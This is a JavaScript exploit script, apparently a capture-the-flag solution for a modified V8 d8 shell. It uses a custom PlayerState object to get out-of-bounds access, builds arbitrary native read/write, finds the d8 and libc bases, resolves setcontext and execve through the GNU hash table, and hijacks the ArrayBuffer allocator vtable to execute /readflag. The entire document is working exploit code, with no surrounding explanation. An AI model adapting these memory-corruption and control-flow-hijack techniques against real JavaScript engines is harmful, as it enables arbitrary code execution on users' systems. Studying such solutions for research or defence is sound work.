function ftoi(f){ let dv=new DataView(new ArrayBuffer(8)); dv.setFloat64(0,f,true); return dv.getBigUint64(0,true); }
function h(x){return "0x"+x.toString(16);}
function log(...a){ print(...a); }

// Stage 1: in-cage OOB via PlayerState patchSlot32.
let arrs=[]; for(let i=0;i<32;i++) arrs.push([1.1,2.2,3.3,4.4]);
let a=arrs[8], b=arrs[9];
let blob=new PlayerState(0x1000); blob.setStat(0,0x10000n); blob.patchSlot32(a,0x34,1); b.length=0x8000;
let b_el=Number(BigInt.asUintN(32,ftoi(b[5])))-1;
let scan=new PlayerState(0x40000); scan.readSlot32(b,0,0x4000);

// Stage 2: find donor mirror and gain native R/W.
let donor=new PlayerState(0x400000); donor.setStat(0,0x4141414142424242n);
let P=donor.adoptLoadout(donor); scan.readSlot32(b,0,0x4000);
let O=-1; for(let o=0;o<0x10000;o++){ if(scan.getStat(o)===P){O=o;break;} }
if(O<0) throw "F2 not found";
log("b_el",h(b_el),"P",h(P),"O",h(O));
let w=new PlayerState(8);
function setNative(addr){ w.setStat(0,addr); w.patchSlot32(b,O,2); donor.adoptLoadout(donor); }
function nread(addr){ setNative(addr); return donor.getStat(0); }
setNative(P); log("sanity",h(donor.getStat(0)));

// Stage 3: locate d8 base from native metadata.
let meta=(P & ~0xffffffffn)+0x4000n;
setNative(meta);
let set4g=new Set(); let cands55=[];
for(let off=0; off<0x20000; off+=8){
  let v=donor.getStat(off);
  if((v & 0xffffffffn)===0n && v>=0x100000000000n && v<0x800000000000n) set4g.add(v);
  if(v>=0x500000000000n && v<0x600000000000n && (v & 0xffffffffn)!==0n) cands55.push(v);
}
for(let v of set4g){ if(set4g.has(v+0x10000000000n)){ log("cagebase",h(v)); break; } }
cands55.sort((x,y)=>x<y?-1:x>y?1:0);
let bestStart=0, bestCount=0;
for(let i=0;i<cands55.length;i++){
  let j=i; while(j<cands55.length && cands55[j] <= cands55[i]+0x4000000n) j++;
  if(j-i>bestCount){ bestCount=j-i; bestStart=i; }
}
let d8base=0n;
{
  let page=cands55[bestStart] & ~0xfffn;
  for(let wi=0; wi<0x80; wi++){
    let winbase=page-BigInt(wi*0x100000);
    if(winbase<0n) break;
    setNative(winbase);
    for(let po=0xff000; po>=0; po-=0x1000){
      let v=donor.getStat(po);
      if((v & 0xffffffffn)===0x464c457fn){ d8base=winbase+BigInt(po); break; }
    }
    if(d8base!==0n) break;
  }
}
log("d8base",h(d8base));
if(d8base===0n) throw "d8base not found";

// Stage 4: resolve libc from the mprotect GOT entry.
let mprotect=nread(d8base+0x1ed5e60n);
log("mprotect",h(mprotect));
function findElfBase(addr){
  let page=addr & ~0xfffn;
  for(let i=0;i<0x800;i++){
    setNative(page);
    let v=donor.getStat(0);
    if((v & 0xffffffffn)===0x464c457fn) return page;
    page -= 0x1000n;
  }
  return 0n;
}
let libcbase=findElfBase(mprotect);
log("libcbase",h(libcbase));
if(libcbase===0n) throw "libcbase not found";
setNative(libcbase);

function u32o(off){ return Number(donor.getStat(off) & 0xffffffffn); }
function u16o(off){ return Number(donor.getStat(off) & 0xffffn); }
function readCStr(off){
  let s="";
  for(let p=off; p<off+64; p+=8){
    let v=donor.getStat(p);
    for(let i=0;i<8;i++){
      let c=Number(v & 0xffn);
      if(c===0) return s;
      s+=String.fromCharCode(c);
      v >>= 8n;
    }
  }
  return s;
}
let phoff=Number(donor.getStat(0x20) & 0xffffffffn);
let phentsize=u16o(0x36), phnum=u16o(0x38);
let dyn=0;
for(let i=0;i<phnum;i++){
  let ph=phoff+i*phentsize;
  if(u32o(ph)===2){ dyn=Number(donor.getStat(ph+0x10) & 0xffffffffn); break; }
}
let strtab=0, symtab=0, hash=0, gnuhash=0;
for(let off=dyn; ; off+=16){
  let tag=u32o(off);
  if(tag===0) break;
  let val=donor.getStat(off+8);
  let voff = val>=libcbase ? Number(val-libcbase) : Number(val & 0xffffffffn);
  if(tag===5) strtab=voff;
  if(tag===6) symtab=voff;
  if(tag===4) hash=voff;
  if(tag===0x6ffffef5) gnuhash=voff;
}
log("dyn",h(BigInt(dyn)),"strtab",h(BigInt(strtab)),"symtab",h(BigInt(symtab)),"hash",h(BigInt(hash)),"gnuhash",h(BigInt(gnuhash)),"phoff",h(BigInt(phoff)),"phnum",phnum);
function gnuHash(name){
  let h=5381;
  for(let i=0;i<name.length;i++) h=((h<<5)+h+name.charCodeAt(i))>>>0;
  return h>>>0;
}
function findSym(name){
  if(gnuhash!==0){
    let nb=u32o(gnuhash), symoff=u32o(gnuhash+4), bloomSize=u32o(gnuhash+8);
    let bucketsOff=gnuhash+16+bloomSize*8;
    let chainsOff=bucketsOff+nb*4;
    let h=gnuHash(name);
    let b=u32o(bucketsOff+(h%nb)*4);
    if(b>=symoff){
      let idx=b;
      for(;;){
        let chain=u32o(chainsOff+(idx-symoff)*4);
        if((chain|1)===(h|1)){
          let sym=symtab+idx*24;
          let nameoff=u32o(sym);
          if(readCStr(strtab+nameoff)===name) return libcbase+donor.getStat(sym+8);
        }
        if(chain&1) break;
        idx++;
      }
    }
    return 0n;
  }
  let nsyms=6000;
  if(hash) nsyms=Number(donor.getStat(hash+4) & 0xffffffffn);
  for(let i=0;i<nsyms;i++){
    let sym=symtab+i*24;
    let nameoff=u32o(sym);
    if(nameoff===0) continue;
    if(readCStr(strtab+nameoff)===name) return libcbase + donor.getStat(sym+8);
  }
  return 0n;
}
let setcontext=findSym("setcontext");
let execve=findSym("execve");
log("setcontext",h(setcontext),"execve",h(execve));
if(setcontext===0n||execve===0n) throw "libc symbols missing";

// Reuse the real ArrayBuffer::Allocator object; overwrite it with a fake
// ucontext that execve()s /readflag.
let scratch=new PlayerState(0x4000);
let SP=scratch.adoptLoadout(scratch);
let vtable=SP+0x800n;
let fpstate=SP+0x1000n;
let newrsp=SP+0x2000n;
let path=SP+0x100n;
scratch.setStat(0x100,0x616c66646165722fn); // "/readfla"
scratch.setStat(0x108,0x67n);                // "g\0"
setNative(d8base+0x1f32950n);
let A=donor.getStat(0);
log("allocator",h(A));

for(let i=0;i<0x40;i++) scratch.setStat(0x800+i*8,setcontext);
setNative(A);
for(let o=0x08;o<0x1c8;o+=8) donor.setStat(o,0n);
donor.setStat(0x00,vtable);       // vtable pointer / uc_flags
donor.setStat(0x68,path);         // rdi = "/readflag"
donor.setStat(0x70,0n);           // rsi = NULL
donor.setStat(0x88,0n);           // rdx = NULL
donor.setStat(0xa0,newrsp);       // rsp
donor.setStat(0xa8,execve);       // rip = execve
donor.setStat(0xe0,fpstate);      // fpregs pointer
donor.setStat(0x1c0,0x1f80n);     // mxcsr
scratch.setStat(0x2000,0n);
log("scratch",h(SP),"path",h(path),"setcontext",h(setcontext),"execve",h(execve));
new ArrayBuffer(0x1000);
log("returned");
